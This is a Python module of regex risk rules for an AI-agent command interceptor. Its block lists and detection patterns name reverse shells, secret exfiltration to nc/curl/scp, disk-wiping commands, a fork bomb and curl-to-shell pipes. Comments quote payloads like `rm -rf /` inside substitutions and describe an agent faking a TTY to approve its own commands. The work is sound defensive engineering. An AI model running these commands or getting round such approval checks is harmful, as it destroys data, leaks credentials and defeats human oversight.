"""Centralized risk assessment rules.

Single source of truth — imported by command_interceptor, audit_logger, and config_schema.

Risk patterns are matched against a *sanitized* view of the command line (see
``sanitize_command_for_matching``), not the raw string: quoted text that a
command consumes as DATA (a commit message, a PR body, an ``echo`` argument)
must not be mistaken for a command, while quoted text that a shell or eval
wrapper EXECUTES (``bash -c "…"``, ``eval "…"``) must still be scanned.
"""
from __future__ import annotations

import re

# Directories where `rm -rf /<dir>` is catastrophic (data loss / unbootable).
_CRITICAL_DIRS = "home|etc|usr|boot|root|sys|proc|lib|lib64|bin|sbin|opt"
# Where a path ends in the shell: whitespace, end of input, or a token end
# (; & | ) < > or a backtick). `rm -rf /;` is still `rm -rf /` (sable-5adm).
_PATH_END = r"([\s;&|)<>`]|$)"

# Wrappers that run their argument as the command: `sudo -E mkfs …`,
# `timeout 5 fdisk …`, `sh -c "mkfs …"`. Trailing flags and a bare numeric
# argument (timeout's duration, nice's level) are consumed so the tool name is
# still the next token.
_COMMAND_WRAPPERS = (
    "sudo|doas|env|command|time|exec|nohup|nice|ionice|timeout|stdbuf"
    "|strace|watch|xargs|sh|bash|zsh|dash|ash|ksh"
)

# Start of a command: the beginning of the line, just after a shell operator or
# a `then`/`do`/`else` keyword, or just after one of the wrappers above. Leading
# VAR=value assignments and an absolute path (`/sbin/mkfs.ext4`) are allowed
# between that point and the tool name.
#
# Disk tools are catastrophic when INVOKED, not when named. Bare `mkfs`,
# `fdisk` and `parted` substrings hard-blocked `vim departed.md` (sable-7dfe).
# Each alternative is here because a real invocation escaped without it.
_COMMAND_POSITION = (
    rf"(?:^|[\n;&|(`][^\S\n]*|\b(?:{_COMMAND_WRAPPERS})\s+(?:-\S+\s+|\d+\s+)*"
    r"|\b(?:then|do|else)\s+)(?:\w+=\S*[^\S\n]+)*(?:[\w.-]*/)*"
)

# The disk-tool pattern looks for a command start before the tool, and that
# search grows with the square of the line on long runs of short statements.
# It can only match where a disk tool is named, so it first checks that once,
# from the start of the text, and a long line without one is rejected in
# linear time.
_DISK_TOOL_NAMED = r"^(?=[\s\S]*(?:mkfs|fdisk|parted))[\s\S]*?"

# Partition/filesystem tools that destroy a disk. `mkfs.<fs>` covers the
# ext4/xfs/btrfs spellings; `s?fdisk` covers both fdisk and sfdisk.
_DISK_TOOLS = r"(?:mkfs(?:\.[a-z0-9]+)?|s?fdisk|parted)"

# Reverse shells -- an interactive shell handed to an attacker over a socket. In
# an agent-security product these must never rate low/allowed (sable-0ki7:
# evaluate_command rated them low). Folded into CRITICAL so they are hard-blocked
# with no policy opt-out. Matched against the sanitized command (see
# assess_command_risk), so an eval's -c/-e argument is inlined and quoted prose is
# redacted. Parity with the Node sources in node/src/core/risk-rules.ts; benign
# look-alikes (nc -z, OpenBSD nc -C host 25, socat - TCP:h:p, docker.socket,
# --socket-path ... /bin/bash, trace=socket /bin/sh, ls config/dev/tcp/,
# `import socket; print(...)`) covered with no false positive by the test suite.
# Known limits fail OPEN because the payload is unreadable after sanitization, not
# because a pattern is loose (tracked for follow-up, not papered over with a broad
# rule that would hard-block benign commands): a payload piped into a non-shell
# interpreter (`echo '<code>' | python3`); a variable-split or base64/$() blob;
# the quoted-operand forms of php -r, gawk, telnet, rcat. (socat's quoted
# EXEC:/SYSTEM: program is read: socat is code-carrying, sable-gmgh.)
# `... | sh` and base64-into-shell still degrade to high via shell_program_from_stream.
_REVERSE_SHELL_PATTERNS: list[str] = [
    # bash/zsh net redirect `>& /dev/tcp/host/port`: output to the socket or
    # fd duplication onto it (`>`, `>&`, `&>`, `<>`, `<&`), or a shell reading
    # its program from it (`bash < /dev/tcp/...`; `-c` excluded so the inlined
    # payload is not mistaken for the shell's stdin). A read-only redirect (the
    # wait-for-port idiom `bash -c '</dev/tcp/h/p'`, `cat < /dev/tcp/...`) and a
    # path component (`ls config/dev/tcp/`) do not match.
    r"((>|<>|[<>]&)\s*|\b(ba|z|da|k|a)?sh(\s+-[abd-z]+)*\s*<\s*)/dev/(tcp|udp)/",
    # ...or an interactive shell anywhere beside the pseudo-device.
    r"^(?=[\s\S]*(^|[\s<>&;|])/dev/(tcp|udp)/)(?=[\s\S]*\b(ba|z|da|k|a)?sh\s+-[a-z]*i)",
    # netcat exec flag: `-e` anywhere in a short cluster (`-e`/`-ve`/`-nve`) or
    # long `--exec`/`--sh-exec`/`--lua-exec`. `-c` omitted: after case-folding it
    # collides with OpenBSD `nc -C` (CRLF); no benign nc cluster carries `e`.
    r"\b(nc|ncat|netcat)\b[^|;&]*\s(-[a-z]*e\b|--(sh-|lua-)?exec\b)",
    # named-pipe relay: fifo AND netcat AND a shell (any order); a fifo beside a
    # benign `nc -z`/`nc -l` health check lacks the shell and does not match
    r"^(?=[\s\S]*\b(mkfifo|mknod)\b)(?=[\s\S]*\b(nc|ncat|netcat)\b)(?=[\s\S]*(/bin/(ba)?sh|\b(ba)?sh\b[^\n]*-i))",
    # socat with a program endpoint (`EXEC:`/`SYSTEM:`); not a plain relay
    r"\bsocat\b[\s\S]*\b(exec|system):",
    # interpreter socket one-liner, part A: a socket *call* (not the bare word,
    # in --socket-path/docker.socket/trace=socket) + a spawn that NAMES a shell.
    # Order-independent anchored lookaheads: catches the socket-after-spawn
    # (canonical Node.js) form, and linear (no prefix[\s\S]*suffix backtracking).
    r"""^(?=[\s\S]*(socket\.socket|\bsocket\s*\(|tcpsocket\.|io::socket|pf_inet|sock_stream|net\.socket))(?=[\s\S]*(pty\.spawn|/bin/(ba)?sh|(os\.system|system|exec|popen|spawnsync|spawn|subprocess\.(call|run|popen|check_output|check_call))\s*[\s(\[{"']*/?(bin/)?(ba|z|da|a|k)?sh\b))""",
    # interpreter socket one-liner, part B: a socket call + a generic exec/system
    # + socket-fd wiring (dup2/fileno/pipe/redirect/read-loop). Catches forms
    # whose shell name arrives from the socket at runtime (perl `system $_ while
    # <$s>`, a node `.pipe()` bridge) without hard-blocking a benign socket
    # script that merely shells out (which has no such wiring).
    r"^(?=[\s\S]*(socket\.socket|\bsocket\s*\(|tcpsocket\.|io::socket|pf_inet|sock_stream|net\.socket))(?=[\s\S]*(\bexec\b|\bsystem\b|os\.system|subprocess\.|\bpopen\s*\(|\bspawn\s*\())(?=[\s\S]*(dup2|fileno|\.pipe\s*\(|<&|>&|fdopen|while\s*<))",
    # zsh TCP-module reverse shell (`zmodload zsh/net/tcp; ztcp host port; ...`)
    r"\bzmodload\b[\s\S]*zsh/net/tcp",
    # powershell/pwsh TCPClient reverse shell (cross-platform pwsh on Linux too)
    r"system\.net\.sockets\.tcpclient",
]

# Catastrophic, irreversible commands. Hard-blocked unconditionally — no policy,
# mode, or deny-list can opt out of them.
CRITICAL_PATTERNS: list[str] = [
    # rm -rf / (root only, any flag order: -rf, -fr, -r -f, -f -r). `/*` is the
    # root's every entry, so it is the same catastrophe as `/` (sable-e7ju).
    rf"rm\s+(-[a-z]*r[a-z]*\s+)*-[a-z]*f[a-z]*\s+/\*?{_PATH_END}",
    rf"rm\s+(-[a-z]*f[a-z]*\s+)*-[a-z]*r[a-z]*\s+/\*?{_PATH_END}",
    # rm -rf on critical top-level directories
    rf"rm\s+(-[a-z]*r[a-z]*\s+)*-[a-z]*f[a-z]*\s+/({_CRITICAL_DIRS})(/|{_PATH_END})",
    rf"rm\s+(-[a-z]*f[a-z]*\s+)*-[a-z]*r[a-z]*\s+/({_CRITICAL_DIRS})(/|{_PATH_END})",
    r":\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:",
    r"\bdd\b[^|;&]{0,300}\bof=/dev/(?:sd|nvme|vd|xvd|hd|mmcblk|disk|md\d|dm-|mapper/)",
    r">\s*/dev/(?:sd|nvme|vd|xvd|hd|mmcblk|disk|md\d|dm-|mapper/)",
    rf"{_DISK_TOOL_NAMED}{_COMMAND_POSITION}{_DISK_TOOLS}{_PATH_END}",
    *_REVERSE_SHELL_PATTERNS,
]

# sable-07ld: a secret read and sent off the machine in one command (the payload
# of a prompt injection), and the catastrophic infrastructure deletes. Approval,
# not a hard block: a source alone (cat ~/.ssh/id_rsa) or a sink alone (curl -d
# with literal data) stays low. Kept byte-identical with risk-rules.ts.
_EXFIL_SOURCE = r"(?:(?:~|\$home|\$\{home\}|/home/[^/\s]+|/root|/users/[^/\s]+)/\.(?:ssh(?:/(?![\w.-]*\.pub\b)|(?=[\s'\"|;&)]|$))|aws/|gnupg|config/gh/|config/gcloud/|kube/config|docker/config\.json|netrc|npmrc|pypirc|git-credentials)|(?:^|[\s/=@'\"])\.env(?!\.(?:example|sample|template|dist)\b)(?:\.[\w-]+)?(?=$|[\s'\"|;&)])|\bprintenv\b|(?:^|[|;&(]\s*)env\s*\||\bgh\s+auth\s+token\b|\baws\s+configure\s+export-credentials\b|\bgcloud\s+auth\s+print-access-token\b)"
_EXFIL_SINK = r"(?:\b(?:nc|ncat|netcat|socat|telnet)\b|\bcurl\b[^|;&]{0,300}\s(?:-d|--data(?:-binary|-raw|-urlencode)?|--form|-t|--upload-file)(?:[\s=]|$)|\bcurl\b[^|;&]{0,300}\s-f\s*['\"]?[\w.-]*=@|\bwget\b[^|;&]{0,300}--post-(?:data|file)|\b(?:scp|rsync)\b[^|;&]{0,300}\s[\w.-]*@?[\w.-]+:|\|\s*ssh\b)"

# A secret source and a network sink in one command (sable-07ld).
EXFIL_PATTERN = rf"^(?=[\s\S]*{_EXFIL_SOURCE})(?=[\s\S]*{_EXFIL_SINK})"

HIGH_PATTERNS: list[str] = [
    EXFIL_PATTERN,
    r"\b(?:terraform|tofu)\s+(?:-\S+\s+)*destroy\b",
    r"\b(?:terraform|tofu)\s+apply\b[^|;&]{0,300}\s-destroy\b",
    r"\bkubectl\s+delete\s+(?:-\S+\s+)*(?:ns|namespaces?)(?:[\s/]|$)",
    r"\bkubectl\s+delete\b[^|;&]{0,300}\s--all\b",
    r"\baws\s+s3\s+rb\b",
    r"\baws\s+s3\s+rm\b[^|;&]{0,300}--recursive\b",
    r"\bgcloud\s+projects\s+delete\b",
    r"\baz\s+group\s+delete\b",
    # sable-lbyp: a pseudo-terminal wrapper around rafter's own approval prompt.
    # `rafter agent exec` grants approval only to a person at a TTY; `script`,
    # `expect`, `unbuffer`, `socat` and Python's pty module manufacture one and
    # can type "yes". Wrapping rafter in any of them is itself the signal.
    r"\b(?:script|expect|unbuffer|socat)\b.*\brafter(?:-cli)?\s+agent\s+exec\b",
    # Scoped to `agent exec` exactly as the sibling above is. Without the
    # subcommand this matched ANY rafter invocation wrapped in Python's pty
    # module -- `rafter --version`, `rafter audit`, `rafter secrets scan` all
    # went low -> high. That contradicts this patch's own principle that only
    # `agent exec` carries a command, and in headless CI a HIGH with stdin not
    # a TTY is DENIED outright (exit 1), turning a previously-succeeding call
    # into a hard failure.
    r"\bpty\.(?:spawn|fork|openpty)\b.*\brafter(?:-cli)?['\",\s]+agent['\",\s]+exec\b",
    r"rm\s+(-[a-z]*r[a-z]*\s+)*-[a-z]*f[a-z]*",   # rm -rf, -fr, -r -f, -f -r
    r"rm\s+(-[a-z]*f[a-z]*\s+)*-[a-z]*r[a-z]*",   # reversed order
    r"sudo\s+rm",
    r"\bchmod\b[^|;&]{0,200}?\s(?:0?777|[ug]*[oa][ugoa]*\+rwx)(?=\s|$)",
    r"^(?=[\s\S]*\b(?:curl|wget)\b)(?=[\s\S]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:bash|sh|zsh|dash|ksh)\b)",
    # sable-mktm: an interpreter run on the download, not given it as data.
    r"^(?=[\s\S]*\b(?:curl|wget)\b)(?=[\s\S]*\|\s*(?:sudo\s+(?:-\S+\s+)*)?(?:python[\d.]*|perl|node|ruby|php)(?:\s+-)?\s*(?:$|[|;&)]))",
    r"^(?=[\s\S]*\bwget\b)(?=[\s\S]*\|\s*(bash|sh|zsh|dash)\b)",
    r"git\s+push\b.*\s--force\b",                          # --force anywhere after push
    r"git\s+push\b.*\s-[a-zA-Z]*f\b",                     # -f or combined flags like -vf
    r"git\s+push\b.*\s--force-(with-lease|if-includes)\b", # specific force variants
    r"git\s+push\s+\S*\s+\+",                             # refspec force: git push origin +main
    r"docker\s+system\s+prune",
    r"npm\s+publish",
    r"pypi.*upload",
]

MEDIUM_PATTERNS: list[str] = [
    r"sudo", r"chmod", r"chown", r"systemctl",
    r"service", r"\bkill\s+(?:-9|-(?:sig)?kill|-s\s+(?:sig)?kill|--signal[=\s]+(?:sig)?kill)\b", r"pkill", r"killall",
]

# Default policy deny-list. Identical to the built-in unconditional hard-block
# set: a deny-list entry hard-denies, so the *defaults* must never match a merely
# approval-grade command. (The old literals — e.g. the substring "rm -rf /" —
# hard-denied `rm -rf /tmp/build`, which is HIGH and belongs in
# DEFAULT_REQUIRE_APPROVAL, not in a deny-list.)
DEFAULT_BLOCKED_PATTERNS: list[str] = list(CRITICAL_PATTERNS)

DEFAULT_REQUIRE_APPROVAL: list[str] = [
    "rm -rf",
    "sudo rm",
    r"^(?=[\s\S]*\bcurl\b)(?=[\s\S]*\|\s*(bash|sh|zsh|dash)\b)",
    r"^(?=[\s\S]*\bwget\b)(?=[\s\S]*\|\s*(bash|sh|zsh|dash)\b)",
    "chmod 777",
    "git push --force",
    "git push -f",
    "git push --force-with-lease",
    "git push --force-if-includes",
    r"git push .* \+",
]


# ---------------------------------------------------------------------------
# Argument-aware command sanitizer
# ---------------------------------------------------------------------------
#
# The risk patterns above describe *shell commands*. Matching them against the
# raw command line treats quoted argument text as if it were a command, so
#
#     gh pr create --body "…don't git push --force…"
#     git commit -m "don't git push --force"
#
# were flagged as force-pushes. Simply ignoring quoted text is NOT a fix: a shell
# or eval wrapper *executes* its quoted argument, so `bash -c "rm -rf /"` must
# still hard-block. The sanitizer is therefore argument-aware:
#
#   * tokenize respecting quotes, escapes, command substitution and redirects;
#   * split on chain operators (`;` `&&` `||` `|` `&`), keeping them in place so
#     pipeline rules (`curl … | bash`) still match;
#   * a shell's `-c` argument IS a command -> recursively sanitize and inline it;
#   * `$(…)` / backticks (outside single quotes) ARE commands -> same;
#   * arguments a command consumes as text (`echo`/`grep` operands, `-m`,
#     `--body`, …) and prose-shaped quoted arguments are DATA -> redacted;
#   * everything else is preserved byte for byte.
#
# Known limitation: an *unrecognized* evaluator that takes a bare quoted command
# string with no `-c`/`-e`-style flag (e.g. a bespoke `myrunner "rm -rf /"`) has
# its argument treated as data. Anything reached through a real shell, an eval
# flag, a substitution, or an unquoted argument is still scanned.

# Shells whose `-c` argument is a command string to execute.
_SHELL_EXECS = {"bash", "sh", "zsh", "dash", "ksh", "ash", "fish", "su"}

# Programs that run text, as the command word. Spelling one with quotes or a
# backslash (``e'v'al``, ``"bash"``, ``\eval``) changes nothing for the shell,
# so it only serves to hide the word from a reader.
_QUOTED_RUNNERS = {"eval", "source", ".", "bash", "sh", "zsh", "dash", "ksh", "ash", "fish", "su"}
# Of those, the ones that run nothing without an argument (``'.'||`` in SQL).
_RUNNERS_NEEDING_AN_ARGUMENT = {"eval", "source", "."}


def _names_quoted_runner(s: str) -> bool:
    """True if a command word from _QUOTED_RUNNERS is quoted or escaped. A data
    heredoc body is left out: a quoted ``'.'`` on a line of SQL is not a
    command."""
    pieces, unterminated = _tokenize(_strip_heredoc_bodies(s))
    if unterminated:
        return False
    seg: list[_Piece] = []

    def check() -> bool:
        exec_piece = _resolve_exec_piece(seg)
        if exec_piece is None or not (exec_piece.quoted or exec_piece.escaped):
            return False
        name = _exec_name(exec_piece.text)
        if name not in _QUOTED_RUNNERS:
            return False
        rest = seg[seg.index(exec_piece) + 1:]
        return name not in _RUNNERS_NEEDING_AN_ARGUMENT or any(p.op is None for p in rest)

    for p in pieces:
        if p.op is not None and p.op in _CHAIN_OPS:
            if check():
                return True
            seg = []
            continue
        seg.append(p)
    return check()

# Execs whose arguments are executable text (a remote command, a script).
_EVAL_EXECS = {
    # `trap 'cmd' EXIT` registers a command string that runs when the shell
    # LEAVES. The payload is an ordinary quoted operand, so without this it is
    # redacted as prose exactly as `echo "..."` correctly is. The deferral
    # changes the deny message and the audit trail, not the decision. (rf-zvll A2)
    "trap",
    "eval",
    "exec",
    "ssh",
    "sshpass",
    "xargs",
}

# Flags carrying an executable string (`bash -c`, `python -c`, `mysql -e`, `find -exec`).
_EVAL_FLAGS = {"-c", "-e", "--command", "--execute", "--eval", "-exec", "--exec"}

# Prefix wrappers that delegate to the command that follows them.
_TAIL_WRAPPERS = {
    "unbuffer",  # expect's pty wrapper: delegates to the command that follows (sable-lbyp)
    "sudo", "doas", "env", "nohup", "timeout", "nice", "ionice",
    "time", "watch", "setsid", "stdbuf", "chrt", "command",
}

# Commands whose operands are pure text data — searching or printing, never executing.
_TEXT_EXECS = {"echo", "printf", "grep", "egrep", "fgrep", "rg", "ag", "ack"}

# Flags whose value is human prose (a message, a body, a title) — never a command.
_TEXT_FLAGS = {
    "-m", "--message", "--body", "--body-text", "--title", "--description",
    "--reason", "--notes", "--subject", "--comment", "--annotation",
}

# Operators that chain independent commands.
_CHAIN_OPS = {";", "&&", "||", "|", "&"}



# Operators whose following token is a redirect target (a path — never data).
# `<<<` is deliberately ABSENT: it is a here-STRING, and its operand is stdin
# CONTENT, not a path. Treating it as a redirect target left the text untouched,
# which over-blocked a data owner (`cat <<< "…rm -rf /…" > notes.md` classified
# critical -- #230's shape, one operator over) and under-blocked a shell one
# (`bash <<< "rm -rf /"` classified high, though the shell runs it). Falling
# through to the ordinary operand path asks the question the heredoc work
# already answers: does this command execute what it reads? (sable-4nt2)
_REDIRECT_OPS = {">", ">>", "<", "<<"}

# Bound on recursion through nested shell wrappers / substitutions.
_MAX_SANITIZE_DEPTH = 8

_ENV_ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_SHELL_C_FLAG = re.compile(r"^-[a-z]*c$")
_LONG_FLAG_WITH_VALUE = re.compile(r"^(--[a-z][a-z-]*)=")
_NUMERIC_ARG = re.compile(r"^\d+[a-z]*$", re.IGNORECASE)
_WHITESPACE = re.compile(r"\s")

# A heredoc introducer: `<<`, optional `-`/`~` (indented-terminator forms), an
# optional quote around the delimiter, and the delimiter word. Group 1 is the
# dash/tilde, group 3 is the delimiter name.
_HEREDOC_START = re.compile(
    # The `(?<!<)` / `(?!<)` guards are load-bearing: without them `<<<`
    # matches starting at its SECOND `<`, so `cat <<< "hello"` is read as a
    # heredoc with delimiter `hello`, no terminator is ever found, and every
    # line after it is stripped — silently hiding whatever came next from the
    # classifier, hard block included.
    r"(?<!<)<<(?!<)([-~]?)\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\2"
)
# Chain/pipe operators, used to find the statement that owns a heredoc.
_CHAIN_SPLIT = re.compile(r"\|\||&&|[;|&]")


class _Piece:
    """A word or an operator, with its span in the source string."""

    __slots__ = ("start", "end", "op", "text", "quoted", "substs", "escaped")

    def __init__(
        self,
        start: int,
        end: int,
        op: str | None,
        text: str,
        quoted: bool,
        substs: list[str],
        escaped: bool = False,
    ) -> None:
        self.start = start
        self.end = end
        self.op = op
        self.text = text
        self.quoted = quoted
        self.substs = substs
        # Whether an unquoted backslash escaped a character in the word. The
        # shell removes it -- `r\m` and `\rm` run `rm` (sable-e7ju) -- so
        # `text` is what runs while the source span still holds the backslash.
        self.escaped = escaped


def _is_op_char(c: str) -> bool:
    # \n and \r are statement separators (rf-6pqx): a newline ends a command
    # exactly as ";" does, so a payload on a later line is classified on its own.
    return c in (";", "&", "|", ">", "<", "\n", "\r")


def _read_subst(s: str, i: int) -> tuple[str, int]:
    """Read a `$(…)` substitution starting at `i`; return its contents and next index."""
    j = i + 2
    depth = 1
    inner: list[str] = []
    while j < len(s) and depth > 0:
        ch = s[j]
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth == 0:
                j += 1
                break
        inner.append(ch)
        j += 1
    return "".join(inner), j


def _read_backtick(s: str, i: int) -> tuple[str, int]:
    j = i + 1
    inner: list[str] = []
    while j < len(s) and s[j] != "`":
        inner.append(s[j])
        j += 1
    return "".join(inner), min(j + 1, len(s))


def _tokenize(s: str) -> tuple[list[_Piece], bool]:
    """Split a command line into words and operators, respecting quotes/substitutions.

    Returns (pieces, unterminated). `unterminated` is True when a quote was never
    closed — the parse is then unreliable and the caller must FAIL CLOSED
    (match the raw string) rather than trust a desynchronized sanitization
    (se-y6vo: `$'a\\'b'` desyncs quote state and swallows a trailing payload).
    """
    pieces: list[_Piece] = []
    i = 0
    n = len(s)
    unterminated = False

    while i < n:
        c = s[i]

        # Whitespace EXCEPT newlines is skipped; a newline falls through to the
        # operator branch below so it becomes a statement separator (rf-6pqx).
        if c.isspace() and c not in ("\n", "\r"):
            i += 1
            continue

        # `<(cmd)` / `>(cmd)` -- PROCESS SUBSTITUTION. The content is a command
        # that RUNS, exactly as `$(cmd)` does, so it goes in substs and the
        # existing recursive scan handles it with no new rule.
        #
        # Without this the tokenizer never forms the construct: it emits op `<`,
        # which is in _REDIRECT_OPS, so `(cmd` becomes a redirect TARGET and is
        # left untouched, while the remaining words are redacted as the host's
        # data operands. TWO independent wrong decisions that conspire --
        # `ack <(rm -rf /)` sanitized to `ack <(rm    `, the harmless-looking
        # head preserved and the dangerous tail deleted. Fixing either alone
        # leaves the bypass, which is worth knowing when reviewing this. (rf-zvll)
        if c in ("<", ">") and i + 1 < n and s[i + 1] == "(":
            start = i
            inner, i = _read_subst(s, i)
            pieces.append(_Piece(start, i, None, "", False, [inner]))
            continue

        if _is_op_char(c):
            start = i
            if c in ("\n", "\r"):
                # Normalize a line break (incl. CRLF) to a ";" separator piece.
                i += 1
                pieces.append(_Piece(start, i, ";", ";", False, []))
                continue
            two = s[i:i + 2]
            # `<<<` before `<<`, or it tokenizes as `<<` + `<` and the
            # here-string operand becomes a redirect target -- left untouched,
            # which is how it ended up both over- and under-blocked
            # (sable-4nt2).
            three = s[i:i + 3]
            if three == "<<<":
                op = three
            elif two in ("&&", "||", ">>", "<<"):
                op = two
            else:
                op = c
            i += len(op)
            pieces.append(_Piece(start, i, op, op, False, []))
            continue

        start = i
        text: list[str] = []
        quoted = False
        escaped = False
        substs: list[str] = []

        while i < n:
            ch = s[i]
            if ch.isspace() or _is_op_char(ch):
                break

            if ch == "\\":
                # Line continuation: a backslash immediately before a newline
                # (incl. CRLF) is DELETED by the shell — `r\<NL>m` is `rm`, so
                # the newline must not be absorbed into the word (rf-6pqx/se-y6vo).
                nxt = s[i + 1] if i + 1 < n else ""
                if nxt == "\n":
                    i += 2
                    continue
                if nxt == "\r":
                    i += 2
                    if i < n and s[i] == "\n":
                        i += 1
                    continue
                i += 1
                escaped = True
                if i < n:
                    text.append(s[i])
                    i += 1
                continue

            # Single quotes are inert: no expansion, no substitution.
            if ch == "'":
                i += 1
                quoted = True
                closed = False
                while i < n:
                    if s[i] == "'":
                        closed = True
                        i += 1
                        break
                    text.append(s[i])
                    i += 1
                if not closed:
                    unterminated = True
                continue

            # Double quotes are data, but `$( )` / backticks inside them DO execute.
            if ch == '"':
                i += 1
                quoted = True
                closed = False
                while i < n:
                    if s[i] == '"':
                        closed = True
                        i += 1
                        break
                    if s[i] == "\\":
                        nxt = s[i + 1] if i + 1 < n else ""
                        if nxt == "\n":
                            i += 2
                            continue
                        if nxt == "\r":
                            i += 2
                            if i < n and s[i] == "\n":
                                i += 1
                            continue
                        i += 1
                        if i < n:
                            text.append(s[i])
                            i += 1
                        continue
                    if s[i] == "$" and i + 1 < n and s[i + 1] == "(":
                        inner, i = _read_subst(s, i)
                        substs.append(inner)
                        continue
                    if s[i] == "`":
                        inner, i = _read_backtick(s, i)
                        substs.append(inner)
                        continue
                    text.append(s[i])
                    i += 1
                if not closed:
                    unterminated = True
                continue

            if ch == "$" and i + 1 < n and s[i + 1] == "(":
                inner, i = _read_subst(s, i)
                substs.append(inner)
                continue
            if ch == "`":
                inner, i = _read_backtick(s, i)
                substs.append(inner)
                continue

            text.append(ch)
            i += 1

        pieces.append(_Piece(start, i, None, "".join(text), quoted, substs, escaped))

    return pieces, unterminated


def is_chained_command(command: str) -> bool:
    r"""True if the command contains more than one statement.

    Asked of the TOKENIZER rather than a regex. The first version of this was
    ``re.compile(r"[;|&]|&&|\|\|")``, which omits the newline — and a newline
    has been a statement separator in this module since rf-6pqx. With
    ``^git push origin feature/`` allowlisted, ``git push origin feature/x`` and
    a second line holding ``git push --force origin main`` classified ``allow``.
    The tokenizer already normalises ``\n`` to ``;``, so routing the question
    through it removes the second, narrower definition instead of widening it.
    """
    pieces, _ = _tokenize(command)
    return any(p.op is not None and p.op in _CHAIN_OPS for p in pieces)


def _exec_name(text: str) -> str:
    """`/usr/bin/rm` -> `rm`; used to classify the executable of a segment."""
    return text[text.rfind("/") + 1:].lower()


def _segment_exec(pieces: list[_Piece]) -> str:
    """The effective executable of a segment (`sudo rm -rf /` -> `rm`).

    Used to ask what the NEXT stage of a pipeline does with this stage's output.
    """
    is_redirect_target = [False] * len(pieces)
    for i in range(1, len(pieces)):
        prev = pieces[i - 1]
        if prev.op in _REDIRECT_OPS and pieces[i].op is None:
            is_redirect_target[i] = True
    i = 0
    while i < len(pieces):
        p = pieces[i]
        if p.op is not None or is_redirect_target[i]:
            i += 1
            continue
        if not p.quoted and _ENV_ASSIGNMENT.match(p.text):
            i += 1
            continue
        if not p.quoted and _exec_name(p.text) in _TAIL_WRAPPERS:
            j = i + 1
            while j < len(pieces):
                q = pieces[j]
                if q.op is not None or is_redirect_target[j]:
                    j += 1
                    continue
                if q.text.startswith("-") or _NUMERIC_ARG.match(q.text):
                    j += 1
                    continue
                break
            i = j
            continue
        return _exec_name(p.text)
    return ""


def _process_segment(
    pieces: list[_Piece],
    depth: int,
    out: list[tuple[int, int, str]],
    piped_into_shell: bool = False,
    output_executed: bool = False,
) -> None:
    """Decide which spans of one segment are DATA and which are code."""
    # A word is a redirect target when the piece before it is `>`/`>>`/`<`.
    is_redirect_target = [False] * len(pieces)
    for i in range(1, len(pieces)):
        prev = pieces[i - 1]
        if prev.op in _REDIRECT_OPS and pieces[i].op is None:
            is_redirect_target[i] = True

    # Effective executable: skip env assignments and prefix wrappers (`sudo`,
    # `env`, `timeout 5`, `nice -n 15`, …) to reach the command they delegate to.
    exec_idx = -1
    i = 0
    while i < len(pieces):
        p = pieces[i]
        if p.op is not None or is_redirect_target[i]:
            i += 1
            continue
        if not p.quoted and _ENV_ASSIGNMENT.match(p.text):
            i += 1
            continue
        if exec_idx == -1 and not p.quoted and _exec_name(p.text) in _TAIL_WRAPPERS:
            # Skip the wrapper's own flags and their numeric/duration values.
            j = i + 1
            while j < len(pieces):
                q = pieces[j]
                if q.op is not None or is_redirect_target[j]:
                    j += 1
                    continue
                if q.text.startswith("-") or _NUMERIC_ARG.match(q.text):
                    j += 1
                    continue
                break
            i = j
            continue
        exec_idx = i
        break

    exec_ = "" if exec_idx == -1 else _exec_name(pieces[exec_idx].text)
    is_text_exec = exec_ in _TEXT_EXECS

    # A segment is code-carrying when some part of it is a command string the
    # segment will execute: a shell, an eval-style flag, or an eval-style exec.
    # Its quoted arguments are NOT prose and must stay visible to the patterns.
    has_shell_exec = False
    has_eval_flag = False
    for i, p in enumerate(pieces):
        if p.op is not None or is_redirect_target[i]:
            continue
        if not p.quoted and _exec_name(p.text) in _SHELL_EXECS:
            has_shell_exec = True
        if not p.quoted and p.text.lower() in _EVAL_FLAGS:
            has_eval_flag = True
    # sable-lbyp: rafter's own `agent exec` runs its operand, so the hook must
    # see through its own binary the way it sees through `bash -c`.
    # sable-gmgh: socat's EXEC:/SYSTEM: addresses run a program, so a quoted
    # one (`EXEC:"bash -li",pty`) is a command, not prose.
    code_carrying = (
        has_shell_exec or has_eval_flag or exec_ in _EVAL_EXECS or exec_ == "socat"
        or _rafter_exec_runs_operand(pieces, exec_idx)
    )

    # sable-c6an. Two questions the code conflated:
    #   code_carrying   -- this segment RUNS a command string it was handed
    #   executes_output -- this segment's STDOUT becomes code somewhere else
    #                      (`… | bash`, or a substitution used as a -c script)
    # `bash -c "echo 'rm -rf /'"` is the first and not the second, so its
    # operand stays data; `bash -c "$(echo rm -rf /)"` is the second.
    executes_output = piped_into_shell or output_executed

    seen_shell = False
    pending_script = False
    prev_text_flag = False

    for i, p in enumerate(pieces):
        if p.op is not None:
            prev_text_flag = False
            continue

        is_exec_tok = i == exec_idx
        flag_name = p.text.lower()

        if not p.quoted and _exec_name(p.text) in _SHELL_EXECS:
            seen_shell = True

        # `bash -c <script>` — the next word is a command string, not data.
        if pending_script and not p.text.startswith("-"):
            # The script can be entirely a substitution -- `bash -c "$(…)"` --
            # where `text` is EMPTY and the substitution IS the script. Reading
            # only `text` dropped it (sable-c6an).
            parts: list[str] = []
            if p.text != "":
                parts.append(_sanitize(p.text, depth + 1))
            for sub in p.substs:
                parts.append(_sanitize(sub, depth + 1, True))
            out.append((p.start, p.end, " ".join(parts)))
            pending_script = False
            prev_text_flag = False
            continue

        if seen_shell and not p.quoted and _SHELL_C_FLAG.match(flag_name):
            pending_script = True
            prev_text_flag = False
            continue

        # `$(…)` / backticks execute — scan their contents, drop the literal wrapper.
        if p.substs:
            inner = " ".join(
                _sanitize(s, depth + 1, code_carrying or executes_output)
                for s in p.substs
            )
            out.append((p.start, p.end, inner))
            prev_text_flag = False
            continue

        if is_redirect_target[i]:
            prev_text_flag = False
            continue
        if is_exec_tok:
            # Unquote a quoted executable so quoting the *command name* cannot
            # break the pattern anchors (`"rm" -rf /`, `r"m" -rf /`,
            # `watch "rm -rf /"`). Unquoting only exposes more to the patterns.
            # An escaped one is the same: the shell drops the backslash, so
            # `r\m` runs `rm` and the patterns must see `rm` (sable-e7ju).
            if p.quoted or p.escaped:
                out.append((p.start, p.end, p.text))
            prev_text_flag = False
